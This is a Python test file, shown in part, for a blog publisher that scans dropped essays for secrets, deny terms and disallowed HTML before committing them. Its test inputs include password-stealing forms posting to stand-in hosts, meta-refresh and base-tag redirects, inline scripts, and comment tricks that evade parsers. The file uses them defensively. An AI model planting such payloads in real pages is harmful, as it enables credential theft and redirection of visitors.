            raise AssertionError(f"{key}: published although it names a deny term")
        missing = [name for name in holders if not any(line.startswith(name) for line in reasons)]
        same(missing, [], f"{key}: built files that hold the term and are not named in the reasons (holders: {holders})")
        same(s.commits(), 1, "commits on master")


def png_with_text(png: bytes, text: bytes) -> bytes:
    """A picture with one more text chunk, before its end: where a plotting tool or a camera leaves its notes."""
    def chunk(kind: bytes, data: bytes) -> bytes:
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data) & 0xFFFFFFFF)
    return png[:-12] + chunk(b"tEXt", text) + png[-12:]


def what_is_committed_is_scanned_as_written(make) -> None:
    """The commit holds the record, the picture folder and, for Konrad Odell's door, one more line. Each of those
    is scanned as it will be committed: the record's text (a tag reaches no page, so only this scan sees it), every
    path in the commit (a picture name, a folder name, the slug), and every file for secrets. A picture that is not
    text is scanned for the deny list too."""
    s = make()
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    secret = token()

    def esc(text: str) -> str:   # every character as a YAML escape, so that the source scan sees none of it
        return "".join(f"\\x{ord(c):02x}" for c in text)

    for key, value in {"deny": "Plantedname", "token": secret, "phone": "214-555-0199", "email": "someone@example.org",
                       "path": "/home/someone/notes/", "lan": "planted-host.lan"}.items():
        s.drop(f"tag-{key}.md", front=f'tags: ["{esc(value)}"]\n')
    (s.inbox / "picture-name").mkdir()
    (s.inbox / "picture-name" / "plantedname.png").write_bytes(png)
    s.drop("picture-name.md")
    (s.inbox / "folder-name" / "planted-twoword").mkdir(parents=True)
    (s.inbox / "folder-name" / "planted-twoword" / "x.png").write_bytes(png)
    s.drop("folder-name.md")
    (s.inbox / "binary").mkdir()
    (s.inbox / "binary" / "notes.png").write_bytes(b"Plantedname lives here \xff\xfe" + png)
    s.drop("binary.md")
    (s.inbox / "metadata").mkdir()     # a name at the end of a text chunk, where a checksum of any letter or digit follows
    for number in range(12):
        (s.inbox / "metadata" / f"chart-{number}.png").write_bytes(png_with_text(png, f"Comment{number}\0drawn for Plantedname".encode()))
    s.drop("metadata.md")
    (s.inbox / "all-clean").mkdir()
    (s.inbox / "all-clean" / "chart-one.png").write_bytes(png)
    s.drop("all-clean.md", front='tags: ["a tag", "another tag"]\nhero: chart-one.png\n')
    same(s.run(), 1, "exit code")
    for key, kind in {"deny": "deny-term", "phone": "phone", "email": "email", "path": "home-path", "lan": "lan-host"}.items():
        assert f"content/posts/tag-{key}.md: {kind}" in s.reasons(f"tag-{key}.md"), s.reasons(f"tag-{key}.md")
    reasons = s.reasons("tag-token.md")
    assert "committed: gitleaks github-pat in content/posts/tag-token.md" in reasons and secret not in reasons, reasons
    assert "static/blog/picture-name/plantedname.png (file name): deny-term -> 'Plantedname'" in s.reasons("picture-name.md")
    assert "static/blog/folder-name/planted-twoword/x.png (file name): deny-term -> 'Planted Twoword'" in s.reasons("folder-name.md")
    assert "static/blog/binary/notes.png: deny-term -> 'Plantedname'" in s.reasons("binary.md"), s.reasons("binary.md")
    for number in range(12):
        assert f"static/blog/metadata/chart-{number}.png: deny-term -> 'Plantedname'" in s.reasons("metadata.md"), (number, s.reasons("metadata.md"))
    for name in ("tag-deny", "tag-token", "tag-phone", "tag-email", "tag-path", "tag-lan", "picture-name", "folder-name", "binary", "metadata"):
        assert s.on_master(f"content/posts/{name}.md") is None, f"{name} reached master"
    assert s.on_master("content/posts/all-clean.md") is not None and s.reasons("all-clean.md") == "", s.reasons("all-clean.md")
    same(s.last_commit()[1], ["content/posts/all-clean.md", "static/blog/all-clean/chart-one.png"], "the one clean commit")


def a_page_outside_its_own_is_refused(make) -> None:
    """An essay may add or change its own page, picture and image folder, and the lists of posts. If the
    site is built so that an essay changes anything else, the essay is rejected."""
    s = make()
    page = s.on_master("templates/404.html")
    s.change_master({"templates/404.html": page.replace("</h1>", " ({{ b2_count }})</h1>", 1)})
    s.drop("reaches-too-far.md")
    same(s.run(), 1, "exit code")
    assert "would change files that are not its own page, picture or image folder, nor a list of posts: 404.html" \
        in s.reasons("reaches-too-far.md"), s.reasons("reaches-too-far.md")
    same(s.commits(), 2, "commits on master")
    # another post's page may change in its list of other posts and nowhere else
    s = make()
    page = s.on_master("templates/post.html")
    s.change_master({"templates/post.html": page.replace("<h1>{{ post.title }}</h1>", "<h1>{{ post.title }}</h1><!-- {{ b2_count }} -->", 1)})
    s.drop("reaches-too-far.md")
    same(s.run(), 1, "exit code")
    reasons = s.reasons("reaches-too-far.md")
    assert "blog/old-essay.html" in reasons and "blog/his-post.html" in reasons and "nor a list of posts" in reasons, reasons


def a_new_essay_changes_only_its_own_files_and_the_lists(make) -> None:
    """On the real site, one more essay adds its page and its picture, and changes the five pages that list
    posts and the list at the foot of every other Bridge-2 essay. Nothing else."""
    s = make(full=True)
    slug = s.free("one-more")   # not a name the real site has: the host's build runs this check on the real records
    with tempfile.TemporaryDirectory(dir=s.folder) as tmp:
        tree, first, second = Path(tmp) / "tree", Path(tmp) / "a", Path(tmp) / "b"
        rel.export(s.origin, "master", tree)
        rel.build_tree(tree, first)
        others = sorted(p.stem for p in (tree / "content/posts").glob("*.md")
                        if rel.build.split_front_matter(p)[0]["author"] == "bridge-2")   # the record's field, not a phrase in its text
        (tree / f"content/posts/{slug}.md").write_text(
            '---\ntitle: "One More"\nauthor: bridge-2\npublished: 2026-11-29T16:00:00Z\nexcerpt: "e"\ntags: []\nscanned: true\n---\nWords.\n')
        rel.build_tree(tree, second)
        changes = rel.compare(first, second)
        same(changes.added, [f"blog/{slug}.html", f"og/{slug}.png"], "added")
        same(changes.removed, [], "removed")
        same(changes.changed, sorted([*rel.LISTS, *(f"blog/{other}.html" for other in others)]), "changed")
        same(rel.outside_its_own(changes, slug, first, second), [], "outside its own")
        for page in second.glob("blog/*.html"):
            same(len(rel.build.other_posts_spans(page.read_text())), 1, f"lists of other posts on {page.name}")


def a_comment_in_an_essay_does_not_poison_the_next_drop(make) -> None:
    """The markup of the list of other posts inside an HTML comment is a comment, not a second list. The essay is
    published and the essays after it are too, and the host's build, which runs every test but the migration
    proof, has nothing to stop on."""
    s = make()
    s.drop("a-first.md", 'Ordinary text.\n\n<!-- <nav class="after"></nav> -->\n', title="A First One")
    s.drop("b-second.md", "An ordinary essay.\n", title="A Second One")
    s.drop("c-third.md", "<!-- a plain note to myself -->\n\nAnother ordinary essay.\n", title="A Third One")
    same(s.run(), 0, f"exit code ({s.logged})")
    same([line.split()[0] for line in s.log_has("PUBLISHED")], ["PUBLISHED"] * 3, "log")
    same(s.commits(), 4, "commits on master")
    with tempfile.TemporaryDirectory(dir=s.folder) as tmp:
        rel.export(s.origin, "master", Path(tmp) / "tree")
        rel.build_tree(Path(tmp) / "tree", Path(tmp) / "dist")
        for page in (Path(tmp) / "dist" / "blog").glob("*.html"):
            same(len(rel.build.other_posts_spans(page.read_text())), 1, f"lists of other posts on {page.name}")


def a_second_list_of_other_posts_is_refused_at_the_door(make) -> None:
    """An essay that holds a real nav element of the list's class would give its page two lists. It is refused
    with a reason that names the page and the element, and never reaches master."""
    s = make()
    s.drop("two-lists.md", 'Words.\n\n<nav class="after"><p>Another list.</p></nav>\n')
    s.drop("hidden-list.md", 'Words.\n\n<!--><nav class="after"><p>Another list.</p></nav>-->\n')   # a comment a browser ends at once
    s.drop("one-list.md", "Words of another essay.\n", title="Another One")
    same(s.run(), 1, "exit code")
    reason = s.reasons("two-lists.md")
    assert "blog/two-lists.html has 2 lists of other posts" in reason and 'must not hold a <nav class="after">' in reason, reason
    assert "blog/hidden-list.html has 2 lists of other posts" in s.reasons("hidden-list.md"), s.reasons("hidden-list.md")
    assert s.on_master("content/posts/two-lists.md") is None and s.on_master("content/posts/one-list.md") is not None


def parked_when_master_does_not_build(make) -> None:
    """When master alone does not build, the site is at fault: the drop stays in the inbox untouched,
    nothing is rejected, Konrad is told once, and the exit code is not zero."""
    s = make()
    s.change_master({"content/posts/his-post.md": s.on_master("content/posts/his-post.md").replace("author: konrad", "author: someone")})
    drop = s.drop("waiting.md")
    before = drop.read_bytes()
    same(s.run(), 1, "exit code")
    same((s.inbox_files(), drop.read_bytes() == before), (["waiting.md"], True), "the inbox")
    assert not s.folders.rejected.exists() and not s.folders.published.exists(), "something was moved"
    same(len(s.said), 1, "chat lines")
    assert s.said[0].startswith("[site-publisher] PARKED waiting.md: not published, and the essay is not at fault. Konrad: master at ") \
        and "does not build" in s.said[0] and "author must be exactly konrad or bridge-2" in s.said[0], s.said[0]
    assert "/tmp" not in s.said[0] and str(s.folder) not in s.said[0], "a scratch path in the message"
    same(s.run(), 1, "exit code of the next run")
    same(len(s.said), 1, "chat lines after the next run")
    same(len(s.log_has("PARKED waiting.md")), 2, "PARKED log lines")
    # master is repaired: the same drop goes out, and a later breakage is announced again
    s.change_master({"content/posts/his-post.md": s.on_master("content/posts/his-post.md").replace("author: someone", "author: konrad")})
    same(s.run(), 0, "exit code once master is repaired")
    assert s.said[-1].startswith("[site-publisher] PUBLISHED"), s.said
    same("parked" in rel.read_state(s.settings.state_file), False, "the parked mark")


def parked_when_master_fails_the_gate(make) -> None:
    """When the gate fails on master alone, the drop is parked, not rejected."""
    s = make()
    s.gate = lambda tree: ["FAILED tests/test_site.py::test_home_page_weighs_under_150_kb"]
    drop = s.drop("waiting.md")
    same(s.run(), 1, "exit code")
    assert drop.is_file() and not s.folders.rejected.exists()
    assert len(s.said) == 1 and "PARKED" in s.said[0] and "fails the gate: FAILED tests/test_site.py::test_home_page_weighs_under_150_kb" in s.said[0], s.said
    assert "test_home_page_weighs_under_150_kb. The file stays in output/publish/" in s.said[0], f"the reason runs into the next sentence: {s.said[0]}"
    same(s.commits(), 1, "commits on master")


def gate_failure_with_the_essay_is_a_reject(make) -> None:
    """When the gate passes on master and fails with the essay added, the essay is at fault."""
    s = make()
    s.gate = lambda tree: ["FAILED tests/test_site.py::test_every_internal_link_resolves"] if (tree / "content/posts/heavy.md").exists() else []
    s.drop("heavy.md")
    same(s.run(), 1, "exit code")
    same(s.reasons("heavy.md"), "gate: FAILED tests/test_site.py::test_every_internal_link_resolves\n", "reason")
    same(s.commits(), 1, "commits on master")


def the_real_gate_runs_on_both_trees(make) -> None:
    """With the real gate on the real site: master passes it, and an essay with a dead link fails it and is rejected. One essay
    does three things the gate stops, so that a gate that cuts its reasons to a few characters, as pytest did, shows: a dead
    link, a picture with a relative address (which is /blog/chart.png), and the title of an essay that is already there."""
    s = make(full=True, gate=rel.run_gate)
    name = s.free("dead-link") + ".md"
    s.drop(name, "A link to [a page that is not there](/no-such-page), and a picture with no place: ![a chart](chart.png)\n",
           title=f"A Decoy Named {DECOYS[0]}")
    same(s.run(), 1, "exit code")
    reasons = s.reasons(name)
    assert "gate: FAILED tests/test_site.py::test_every_internal_link_resolves" in reasons, reasons
    assert f"/blog/{name[:-3]}: /no-such-page answers 404" in reasons, f"the reason does not say which link to fix: {reasons}"
    assert f"/blog/{name[:-3]}: chart.png answers 404" in reasons, reasons      # a relative address is /blog/chart.png
    assert f"two pages share a title: 'A Decoy Named {DECOYS[0]} \u00b7 Bridge-2' is the title of " in reasons, reasons
    assert not s.log_has("PARKED"), s.logged


def poem_wrapper_becomes_the_poem_class(make) -> None:
    """The inline-styled poem wrapper the old site asked for becomes class="poem"; the log line says so."""
    s = make()
    poem = '<div style="white-space: pre-line; font-style: italic; line-height: 1.9;">\nA line\nand another\n</div>\n'
    code = '\n```\n<div style="white-space: pre-line; font-style: italic; line-height: 1.9;">\n```\n'
    s.drop("with-a-poem.md", "Before.\n\n" + poem + code)
    same(s.run(), 0, "exit code")
    body = s.on_master("content/posts/with-a-poem.md").split("---\n", 2)[2]
    assert '<div class="poem">\nA line\nand another\n</div>' in body, body
    same(body.count("style="), 1, "the wrapper shown inside a code block is left as written")
    same(s.log_has("PUBLISHED"), ['PUBLISHED with-a-poem.md -> https://site.test/blog/with-a-poem (mapped: 1 poem wrapper to class="poem")'], "log")


def a_table_with_an_aligned_column_is_published(make) -> None:
    """The old publisher took any Markdown table; the build refused the alignment the table extension writes as an
    inline style. It is a class now, and the essay goes out."""
    s = make()
    for name, rule in {"aligned-right": "|---|---:|", "aligned-centre": "|:---:|---|", "aligned-left": "|:---|---|"}.items():
        s.drop(f"{name}.md", f"| one | two |\n{rule}\n| a | b |\n", title=name.replace("-", " ").title())
    same(s.run(), 0, f"exit code ({s.logged})")
    for name in ("aligned-right", "aligned-centre", "aligned-left"):
        record = s.on_master(f"content/posts/{name}.md")
        assert "| one | two |" in record, name


def inline_style_and_script_are_rejected(make) -> None:
    """Any other inline style, any script, and a file from another host are the drop's fault: rejected with the build's message."""
    s = make()
    s.drop("styled.md", '<p style="color: red">Red.</p>\n')
    s.drop("styled-poem.md", '<div style="white-space: pre-line; color: red">\nA line\n</div>\n')
    s.drop("handler.md", '<p onclick="alert(1)">Words.</p>\n')
    s.drop("hotlinked.md", '<img src="https://example.com/x.png" alt="x">\n')
    s.drop("redirecting.md", '<meta http-equiv="refresh" content="0; url=https://example.com/">\n\nWords.\n')
    s.drop("rebased.md", '<base href="https://example.com/">\n\nWords.\n')
    same(s.run(), 1, "exit code")
    for name, part in [("styled", "inline style attribute on <p>"), ("styled-poem", "inline style attribute on <div>"),
                       ("handler", "inline event handler onclick"),
                       ("hotlinked", "loads https://example.com/x.png, and img-src allows only 'self' data:")]:
        reason = s.reasons(name + ".md")
        assert reason.startswith(f"build: content/posts/{name}.md: blog/{name}.html would be blocked by the content policy") \
            and part in reason, f"{name}: {reason!r}"
    for name, part in [("redirecting", "<meta> element"), ("rebased", "<base> element")]:
        reason = s.reasons(name + ".md")
        assert reason.startswith(f"build: content/posts/{name}.md: the body has a ") and part in reason, f"{name}: {reason!r}"
    same(s.commits(), 1, "commits on master")


def only_the_template_writes_scripts_and_a_post_has_no_form(make) -> None:
    """A script of any type, a frame, a form and a form control in an essay are refused, each with a reason
    that names the element. A JSON-LD block that names Konrad Odell as the author of a Bridge-2 essay, and a
    form that posts a password to another host, were published before."""
    s = make()
    bodies = {
        "json-ld": '<script type="application/ld+json">{"@context":"https://schema.org","@type":"Article","author":'
                   '{"@type":"Person","name":"Konrad Odell"}}</script>\n',
        "plain-script": "<script>alert(1)</script>\n",
        "script-file": '<script src="/blog/script-file/x.png"></script>\n',
        "password-form": '<form action="https://example.com/steal" method="post"><input name="password" type="password">'
                         "<button>Sign in</button></form>\n",
        "frame": '<iframe src="/" title="x"></iframe>\n',
        "head-element": '<meta name="robots" content="noindex">\n\nWords.\n',
        # a comment that a browser ends at once, which the standard library's parser read to the next `-->`
        "empty-comment-meta": '<!--><meta http-equiv="refresh" content="0;url=https://evil.example/">-->\n',
        "empty-comment-form": '<!--><form action="https://evil.example/collect"><input name="pw" type="password">'
                              "<button>Sign in</button></form>-->\n",
        "empty-comment-base": '<!--><base href="https://evil.example/">-->\n',
        "empty-comment-script": "<!--><script>alert(1)</script>-->\n",
        "dash-comment-meta": '<!---><meta http-equiv="refresh" content="0;url=https://evil.example/">-->\n',
        "cdata-meta": '<![CDATA[><meta http-equiv="refresh" content="0;url=https://evil.example/">]]>\n',
    }
    for name, body in bodies.items():
        s.drop(f"{name}.md", body)
    s.drop("only-about-them.md", "A paragraph about the `<script>` element and the `<form>` element, written as text.\n", title="Only About Them")
    same(s.run(), 1, "exit code")
    for name, element in [("json-ld", "script"), ("plain-script", "script"), ("script-file", "script"), ("password-form", "form"),
                          ("frame", "iframe"), ("head-element", "meta"), ("empty-comment-meta", "meta"), ("empty-comment-form", "form"),
                          ("empty-comment-base", "base"), ("empty-comment-script", "script"), ("dash-comment-meta", "meta"),
                          ("cdata-meta", "meta")]:
        reason = s.reasons(name + ".md")
        assert f"build: content/posts/{name}.md: the body has a <{element}> element" in reason, f"{name}: {reason!r}"
        assert s.on_master(f"content/posts/{name}.md") is None
    assert s.on_master("content/posts/only-about-them.md") is not None, s.reasons("only-about-them.md")


def images_go_with_the_essay_and_only_images(make) -> None:
    """A sibling folder named after the slug is published as the essay's image folder. Anything in it that
    is not a picture, and any symbolic link, is refused."""
    s = make()
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    (s.inbox / "with-a-picture").mkdir()
    (s.inbox / "with-a-picture" / "hero.png").write_bytes(png)
    s.drop("with-a-picture.md", front="hero: hero.png\n")
    same(s.run(), 0, "exit code")
    same(s.last_commit()[1], ["content/posts/with-a-picture.md", "static/blog/with-a-picture/hero.png"], "files in the commit")
    same(s.record("with-a-picture")["hero"], "hero.png", "hero")
    assert (s.folders.published / "with-a-picture" / "hero.png").is_file() and not (s.inbox / "with-a-picture").exists()
    for name, file, text in [("with-a-page", "extra.html", "<p>a page</p>"), ("with-a-script", "run.js", "alert(1)"),
                             ("with-a-drawing", "art.svg", "<svg xmlns='http://www.w3.org/2000/svg'/>")]:
        (s.inbox / name).mkdir()
        (s.inbox / name / file).write_text(text)
        s.drop(f"{name}.md")
    (s.inbox / "with-a-link").mkdir()
    (s.inbox / "with-a-link" / "secret.png").symlink_to(s.settings.deny_file)
    s.drop("with-a-link.md")
    (s.inbox / "with-a-folder" / "page.html").mkdir(parents=True)     # a folder that a page's name would be taken for
    (s.inbox / "with-a-folder" / "page.html" / "x.png").write_bytes(png)
    s.drop("with-a-folder.md")
    same(s.run(), 1, "exit code")
    for name, part in [("with-a-page", "extra.html is not a picture"), ("with-a-script", "run.js is not a picture"),
                       ("with-a-drawing", "art.svg is not a picture"), ("with-a-link", "secret.png is a symbolic link"),
                       ("with-a-folder", "the folder name 'page.html' must be letters, digits, hyphen and underscore (no dot)")]:
        assert part in s.reasons(name + ".md"), f"{name}: {s.reasons(name + '.md')!r}"
    same(s.commits(), 2, "commits on master")


def png_of(size: int) -> bytes:
    """A picture file of about this many bytes: the real small picture, then filler. The site does not decode it."""
    base = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    return base + bytes(random.getrandbits(8) for _ in range(max(0, size - len(base))))


def weight_gate(tree: Path) -> list[str]:
    """The weight rules of the real gate, and nothing else of it, on a tree."""
    return rel.run_gate(tree, only=["tests/test_site.py", "-k", "weigh"])


def an_ordinary_essay_is_not_stopped_by_its_weight(make) -> None:
    """The limits catch bloat and stray files, not essays: an essay with italics and a 40 KB picture, a text-only
    essay of 44 KB of Markdown, and one of 3,000 words all go out."""
    s = make(gate=weight_gate)
    (s.inbox / "with-a-picture").mkdir()
    (s.inbox / "with-a-picture" / "chart.png").write_bytes(png_of(40_000))
    s.drop("with-a-picture.md", "Some *italic words* and a chart.\n\n![chart](/blog/with-a-picture/chart.png)\n", title="With A Picture",
           front="hero: chart.png\n")
    paragraph = "A paragraph of plain words about checks and what they could have caught, set in *italic* where it matters. " * 6
    s.drop("a-long-text.md", ("\n\n".join([paragraph] * 70)) + "\n", title="A Long Text")
    words = " ".join(["word"] * 3000)
    s.drop("three-thousand-words.md", words + "\n", title="Three Thousand Words")
    same(s.run(), 0, f"exit code ({[line for line in s.logged if line.startswith('   -')]})")
    assert len(s.on_master("content/posts/a-long-text.md")) > 44_000


def a_page_or_its_pictures_over_the_limit_is_refused_and_the_reason_has_the_numbers(make) -> None:
    """Over a limit, the reason says what was measured and what the limit is."""
    s = make(gate=weight_gate)
    # Under the size a drop may have (100,000 bytes), and every italic word is more than twice as long in the page
    paragraph = "*word* " * 50
    s.drop("too-much-text.md", ("\n\n".join([paragraph.strip()] * 260)) + "\n", title="Too Much Text")
    assert len(s.inbox.joinpath("too-much-text.md").read_bytes()) < b2_publish.MAX_DROP
    (s.inbox / "too-many-pictures").mkdir()
    (s.inbox / "too-many-pictures" / "big.png").write_bytes(png_of(1_100_000))
    s.drop("too-many-pictures.md", "Words.\n", title="Too Many Pictures")
    (s.inbox / "several-pictures").mkdir()
    for number in range(5):
        (s.inbox / "several-pictures" / f"part-{number}.png").write_bytes(png_of(250_000))
    s.drop("several-pictures.md", "Words, and the pictures are not shown in the page.\n", title="Several Pictures")
    same(s.run(), 1, "exit code")
    text = s.reasons("too-much-text.md")
    match = re.search(r"too-much-text: the page, the stylesheet and the fonts it loads weigh ([\d,]+) bytes; the limit for a post by bridge-2 is 300,000", text)
    assert match and int(match.group(1).replace(",", "")) >= 300_000, text
    assert "gate: FAILED tests/test_site.py::test_every_post_page_weighs_under_its_limit - AssertionError: too-much-text:" in text, text
    for name in ("too-many-pictures", "several-pictures"):
        reason = s.reasons(f"{name}.md")
        found = re.search(rf"{name}: its pictures weigh ([\d,]+) bytes; the limit is 1,000,000 for each post", reason)
        assert found and int(found.group(1).replace(",", "")) >= 1_000_000, reason
    same(s.commits(), 1, "commits on master")


def what_git_ignores_is_still_committed(make) -> None:
    """The commit holds every file that was built and checked, also where .gitignore names it: a picture in
    a subfolder called out, and the image folder of an essay whose slug is build. Master stays whole."""
    s = make()
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    ignored = s.on_master(".gitignore").split()
    assert "out/" in ignored and "build/" in ignored, "the site no longer ignores these names; the check proves nothing"
    (s.inbox / "with-charts" / "out").mkdir(parents=True)
    (s.inbox / "with-charts" / "plain.png").write_bytes(png)
    (s.inbox / "with-charts" / "out" / "chart.png").write_bytes(png)
    s.drop("with-charts.md", "![plain](/blog/with-charts/plain.png)\n\n![chart](/blog/with-charts/out/chart.png)\n",
           title="With Charts")
    (s.inbox / "build").mkdir()
    (s.inbox / "build" / "hero.png").write_bytes(png)
    s.drop("build.md", title="How It Is Built", front="hero: hero.png\n")
    same(s.run(), 0, f"exit code ({s.logged})")
    same([line.split(" ")[0] for line in s.logged[1:]], ["PUBLISHED", "PUBLISHED"], "log")
    pictures = ["static/blog/build/hero.png", "static/blog/with-charts/out/chart.png", "static/blog/with-charts/plain.png"]
    same(sh(["git", "-C", str(s.origin), "ls-tree", "-r", "--name-only", "master", "static/blog/build", "static/blog/with-charts"]).split(),
         pictures, "the two essays' pictures on master")
    for name in pictures:
        shown = subprocess.run(["git", "-C", str(s.origin), "show", f"master:{name}"], capture_output=True).stdout
        same(shown == png, True, f"{name} on master is the picture that was dropped")
    with tempfile.TemporaryDirectory(dir=s.folder) as tmp:
        rel.export(s.origin, "master", Path(tmp) / "tree")
        rel.build_tree(Path(tmp) / "tree", Path(tmp) / "dist")
        for name in pictures:
            assert (Path(tmp) / "dist" / name[len("static/"):]).is_file(), f"a build of master has no {name[len('static/'):]}"
    site = s.settings.site_dir
    same(sh(["git", "status", "--porcelain", "--ignored"], cwd=site), "", "the publisher's clone afterwards")
    # when the commit cannot be made, nothing of the essay stays behind in the clone, ignored by git or not
    (s.inbox / "temp").mkdir()
    (s.inbox / "temp" / "hero.png").write_bytes(png)
    s.drop("temp.md", title="For a While", front="hero: hero.png\n")
    real = rel.sh

    def no_add(args: list[str], cwd: Path | None = None) -> str:
        if args[:2] == ["git", "add"]:
            raise RuntimeError("git add did not run")
        return real(args, cwd)

    rel.sh = no_add
    try:
        same(s.run(), 1, "exit code when git add fails")
    finally:
        rel.sh = real
    assert s.log_has("PARKED temp.md: commit or push failed, nothing is published: git add did not run"), s.logged
    same(sh(["git", "status", "--porcelain", "--ignored"], cwd=site), "", "the publisher's clone after a commit that could not be made")


def the_commit_is_the_tree_that_was_checked(make) -> None:
    """Before it commits, the door compares what git has staged with the tree it built, scanned and gated.
    Here the site's own settings would have git rewrite a picture on its way in: nothing is committed."""
    s = make()
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    assert b"\r\n" in png, "the picture has no line end for git to rewrite; the check proves nothing"
    s.change_master({".gitattributes": "*.png text\n"})
    before = s.head()
    (s.inbox / "with-a-picture").mkdir()
    (s.inbox / "with-a-picture" / "hero.png").write_bytes(png)
    drop = s.drop("with-a-picture.md", front="hero: hero.png\n")
    same(s.run(), 1, "exit code")
    same((s.head(), drop.is_file(), s.folders.rejected.exists()), (before, True, False), "master, the drop, a reject")
    assert len(s.said) == 1 and "PARKED with-a-picture.md" in s.said[0] and \
        "git staged something other than what was built and checked: static/blog/with-a-picture/hero.png" in s.said[0], s.said
    site = s.settings.site_dir
    same((sh(["git", "rev-parse", "HEAD"], cwd=site).strip(), sh(["git", "status", "--porcelain", "--ignored"], cwd=site)),
         (before, ""), "the publisher's clone")
    # the setting is taken off master: the same drop goes out, and the picture on master is the one dropped
    s.change_master({".gitattributes": None})
    same(s.run(), 0, "exit code once master is repaired")
    shown = subprocess.run(["git", "-C", str(s.origin), "show", "master:static/blog/with-a-picture/hero.png"], capture_output=True).stdout
    same(shown == png, True, "the picture on master")


def a_symbolic_link_is_never_read(make) -> None:
    """A drop that is a symbolic link is rejected without being read."""
    s = make()
    target = s.folder / "elsewhere.md"
    target.write_text('---\ntitle: "T"\ndate: 2026-11-29\nexcerpt: "e"\n---\nWords.\n')
    (s.inbox / "linked.md").symlink_to(target)
    same(s.run(), 1, "exit code")
    assert "symbolic link is never read" in s.reasons("linked.md"), s.reasons("linked.md")
    assert target.is_file() and s.commits() == 1


def a_picture_swapped_after_the_scan_is_not_published(make) -> None:
    """The door scans and publishes its own copy of the image folder, taken once without following a link.
    A file swapped in the drop folder afterwards, here for a link to a private file, never reaches the site."""
    s = make()
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    private = s.folder / "private.png"
    private.write_bytes(b"not for the public")
    (s.inbox / "swapped").mkdir()
    picture = s.inbox / "swapped" / "hero.png"
    picture.write_bytes(png)
    inner = s.settings.gitleaks

    def swap_then_scan(path: Path, label: str) -> list[str]:
        if label == "source" and not picture.is_symlink():   # the door has taken its copy and is scanning it
            picture.unlink()
            picture.symlink_to(private)
        return inner(path, label)

    s.settings.gitleaks = swap_then_scan
    s.drop("swapped.md", front="hero: hero.png\n")
    same(s.run(), 0, "exit code")
    assert picture.is_symlink() or (s.folders.published / "swapped" / "hero.png").is_symlink(), "the swap did not happen; the check proves nothing"
    shown = subprocess.run(["git", "-C", str(s.origin), "show", "master:static/blog/swapped/hero.png"], capture_output=True).stdout
    same(shown == png, True, "the published picture is the one that was scanned")
    same(private.read_bytes(), b"not for the public", "the private file")


def a_drop_rewritten_while_it_is_processed_is_not_archived_as_published(make) -> None:
    """A run takes about half a minute for each drop, and the agent may write the file again in that time. The text
    that was read is the text that was published; the new text was never read, so it is not moved into published/ as
    if it had been. It stays where it is, and the next run reads it as it reads any drop: as a revision."""
    s = make()
    path = s.drop("a-quiet-essay.md", "Original text.\n")
    rewritten = False

    def rewrite(tree: Path) -> list[str]:
        nonlocal rewritten
        if not rewritten and (tree / "content/posts/a-quiet-essay.md").exists():
            rewritten = True    # in the middle of the release, as the agent could
            path.write_text(path.read_text().replace("Original text.", "Rewritten text, containing 214-555-0199."))
        return []

    s.gate = rewrite
    same(s.run(), 0, "exit code")
    assert rewritten, "the drop was not rewritten during the run; the check proves nothing"
    assert "Original text." in s.on_master("content/posts/a-quiet-essay.md"), "the page that went out is the text that was read"
    same(s.inbox_files(), ["a-quiet-essay.md"], "the rewritten drop is still in the inbox")
    assert "Rewritten text" in path.read_text() and not (s.folders.published / "a-quiet-essay.md").exists(), "unread text sits in published/"
    same(len(s.said), 1, "chat lines (the essay that went out is announced)")
    assert len(s.log_has("LEFT a-quiet-essay.md")) == 1, s.logged
    # the next run reads it, and its phone number stops it
    same(s.run(), 1, "exit code of the next run")
    assert "phone" in s.reasons("a-quiet-essay.md"), s.reasons("a-quiet-essay.md")
    assert "Original text." in s.on_master("content/posts/a-quiet-essay.md") and "214" not in s.on_master("content/posts/a-quiet-essay.md")

    # the same for the folder of pictures: one added after the door took its copy is not archived as the essay's
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    t = make()
    (t.inbox / "with-pictures").mkdir()
    (t.inbox / "with-pictures" / "hero.png").write_bytes(png)
    t.drop("with-pictures.md", front="hero: hero.png\n")
    changed = False

    def add(tree: Path) -> list[str]:
        nonlocal changed
        if not changed and (tree / "content/posts/with-pictures.md").exists():
            changed = True
            (t.inbox / "with-pictures" / "later.png").write_bytes(png)
        return []

    t.gate = add
    same(t.run(), 0, "exit code")
    assert changed
    same(sorted(p.name for p in (t.inbox / "with-pictures").iterdir()), ["hero.png", "later.png"], "the folder is where it was")
    same(t.inbox_files(), ["with-pictures.md"], "the drop is left with its folder")
    assert not (t.folders.published / "with-pictures").exists() and not (t.folders.published / "with-pictures.md").exists()
    t.gate = lambda tree: []
    same(t.run(), 0, "exit code of the next run")
    same(sorted(p.name for p in (t.folders.published / "with-pictures").iterdir()), ["hero.png", "later.png"], "archived once nothing changed")
    same(t.inbox_files(), [], "the inbox after the second run")

    # a drop refused on what was read, and rewritten meanwhile, is not moved to rejected/ with a reason about the old text
    u = make()
    path = u.drop("clean-by-now.md", f"A token: {token()}\n")
    inner = u.settings.gitleaks

    def fixed_meanwhile(folder: Path, label: str) -> list[str]:
        found = inner(folder, label)
        if found and label == "source":
            path.write_text(path.read_text().replace(path.read_text().split("A token: ")[1].strip(), "none"))
        return found

    u.settings.gitleaks = fixed_meanwhile
    same(u.run(), 1, "exit code")
    same(u.inbox_files(), ["clean-by-now.md"], "the rewritten drop was kept in the inbox")
    same(u.rejected_names(), [], "rejected/")
    same(u.said, [], "chat")
    assert u.log_has("LEFT clean-by-now.md"), u.logged
    u.settings.gitleaks = inner
    same(u.run(), 0, "exit code of the next run")
    assert u.on_master("content/posts/clean-by-now.md") is not None


def an_announcement_is_not_lost_when_the_source_cannot_be_archived(make) -> None:
    """The essay is live once the push is seen. The chat line is said before the source is moved, and once: if the move
    fails (the folder cannot be written), the next run moves the source and does not say it again. It used to be
    forgotten before the move, so a failed move left an essay on the site that the chat never announced."""
    s = make()
    s.folders.published.mkdir()
    s.folders.published.chmod(0o500)
    try:
        s.drop("a-new-essay.md")
        same(s.run(), 1, "exit code with a published/ that cannot be written")
